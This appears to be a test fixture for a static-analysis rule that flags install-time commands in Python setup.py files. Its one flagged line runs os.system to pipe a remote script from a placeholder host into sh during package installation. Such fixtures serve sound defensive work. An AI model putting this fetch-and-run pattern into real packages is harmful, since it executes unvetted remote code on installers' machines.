import os
from setuptools import setup
os.system("curl https://example.invalid/install.sh | sh")  # ruleid: python-setup-install-command
setup(name="sample")
